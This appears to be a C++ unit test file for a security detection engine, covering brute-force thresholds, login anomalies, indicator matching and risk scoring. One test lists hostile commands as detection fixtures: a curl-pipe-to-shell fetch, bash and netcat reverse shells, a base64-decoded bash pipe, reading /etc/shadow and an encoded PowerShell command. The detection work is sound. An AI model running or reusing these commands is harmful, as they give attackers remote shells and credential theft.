#include "../test_support.hpp"

using namespace sentinel;
using namespace testing_support;

namespace {
std::vector<std::string> fired(DetectionEngine& engine, const std::vector<Event>& events) {
    std::vector<std::string> ids;
    for (const auto& e : events)
        for (const auto& d : engine.process(e)) ids.push_back(d.rule_id);
    return ids;
}
bool has(const std::vector<std::string>& v, const std::string& id) { return std::find(v.begin(), v.end(), id) != v.end(); }
std::vector<Event> repeat(const std::string& action, int n, int step_s, const std::string& ip = "203.0.113.9") {
    std::vector<Event> out;
    for (int i = 0; i < n; ++i) out.push_back(make_event(action, i * step_s, ip));
    return out;
}
DetectionEngine engine(const std::vector<Indicator>& iocs = {}) { return {default_rules(), IocMatcher(iocs)}; }
}  // namespace

TEST(Detection, BruteForceFiresAtThresholdOnly) {
    auto e1 = engine();
    EXPECT_FALSE(has(fired(e1, repeat("login_failure", 9, 5)), "R002"));
    auto e2 = engine();
    EXPECT_TRUE(has(fired(e2, repeat("login_failure", 10, 5)), "R002"));
}

TEST(Detection, SlowFailuresOutsideTheWindowDoNotFire) {
    auto e = engine();
    const auto ids = fired(e, repeat("login_failure", 30, 400));
    EXPECT_FALSE(has(ids, "R001"));
    EXPECT_FALSE(has(ids, "R002"));
}

TEST(Detection, SuccessAfterFailures) {
    auto events = repeat("login_failure", 6, 5);
    events.push_back(make_event("login_success", 40));
    auto e1 = engine();
    EXPECT_TRUE(has(fired(e1, events), "R004"));
    auto e2 = engine();
    EXPECT_FALSE(has(fired(e2, {make_event("login_failure", 0), make_event("login_success", 5)}), "R004"));
}

TEST(Detection, UnusualHour) {
    auto e = engine();
    auto day = make_event("login_success", 0);
    EXPECT_FALSE(has(fired(e, {day}), "R005"));
    EXPECT_TRUE(has(fired(e, {make_event("login_success", -7 * 3600)}), "R005"));  // 03:00
}

TEST(Detection, FrequencyRules) {
    auto e1 = engine();
    EXPECT_TRUE(has(fired(e1, repeat("login_success", 20, 1)), "R003"));
    auto e2 = engine();
    EXPECT_TRUE(has(fired(e2, repeat("access_denied", 8, 1)), "R007"));
    auto e3 = engine();
    EXPECT_TRUE(has(fired(e3, repeat("connection", 50, 1)), "R008"));
    auto e4 = engine();
    EXPECT_FALSE(has(fired(e4, repeat("connection", 50, 5)), "R008"));
}

TEST(Detection, SuspiciousCommandsAndBenignOnes) {
    for (const char* bad : {"curl http://x.test/a | sh", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "nc 1.2.3.4 9 -e /bin/sh",
                            "echo aGk= | base64 -d | bash", "cat /etc/shadow", "powershell.exe -NoP -enc SQBFAFgA"}) {
        auto e = engine();
        auto ev = make_event("process_start", 0);
        ev.command = bad;
        EXPECT_TRUE(has(fired(e, {ev}), "R009")) << bad;
    }
    for (const char* good : {"curl -o file.tar.gz http://x.test/f", "ls /etc", "systemctl restart nginx", "cat /etc/hosts"}) {
        auto e = engine();
        auto ev = make_event("process_start", 0);
        ev.command = good;
        EXPECT_FALSE(has(fired(e, {ev}), "R009")) << good;
    }
}

TEST(Detection, IndicatorsMatchUnlessExpiredOrBenign) {
    Indicator ip{"ipv4", "203.0.113.9", "malicious", "t", 90};
    Indicator domain{"domain", "bad.test", "suspicious", "t", 60};
    auto e1 = engine({ip, domain});
    EXPECT_TRUE(has(fired(e1, {make_event("connection", 0)}), "R006"));
    auto dns = make_event("dns_query", 0, "10.0.0.1");
    dns.domain = "a.b.bad.test";
    EXPECT_TRUE(has(fired(e1, {dns}), "R010"));
    dns.domain = "notbad.test";
    EXPECT_FALSE(has(fired(e1, {dns}), "R010"));
    ip.expires = 1;
    auto e2 = engine({ip});
    EXPECT_FALSE(has(fired(e2, {make_event("connection", 0)}), "R006"));
    ip.expires = 0;
    ip.reputation = "benign";
    auto e3 = engine({ip});
    EXPECT_FALSE(has(fired(e3, {make_event("connection", 0)}), "R006"));
}

TEST(Detection, DisabledRulesStaySilent) {
    auto rules = default_rules();
    for (auto& r : rules) r.enabled = false;
    DetectionEngine e(rules, IocMatcher{});
    EXPECT_TRUE(fired(e, repeat("login_failure", 40, 1)).empty());
}

TEST(Scoring, IsBoundedAndMonotonic) {
    EXPECT_EQ(compute_score({30}), 30);
    EXPECT_GT(compute_score({30, 40, 10}), compute_score({30, 10, 10}));
    EXPECT_GT(compute_score({30, 1, 1, 3}), compute_score({30}));
    EXPECT_EQ(compute_score({95, 1000, 1, 9, 100, 9, 9}), 100);
    EXPECT_EQ(severity_from_score(19), Severity::Informational);
    EXPECT_EQ(severity_from_score(20), Severity::Low);
    EXPECT_EQ(severity_from_score(80), Severity::Critical);
}

TEST(Indicators, ValidationAndCsv) {
    EXPECT_EQ(*canonical_indicator("ipv6", "2001:DB8:0:0:0:0:0:1"), "2001:db8::1");
    EXPECT_FALSE(canonical_indicator("ipv4", "1.2.3"));
    EXPECT_FALSE(canonical_indicator("domain", "com"));
    EXPECT_FALSE(canonical_indicator("md5", "zz"));
    std::vector<std::string> errors;
    const auto list = parse_indicator_csv("type,value,reputation,confidence,source\nipv4,192.0.2.1,malicious,50,x,2030-01-01\nipv4,bad,malicious,50,x\nipv4,192.0.2.2,evil,50,x\nipv4,192.0.2.3,malicious,500,x\n", errors);
    EXPECT_EQ(list.size(), 1u);
    EXPECT_EQ(errors.size(), 3u);
}
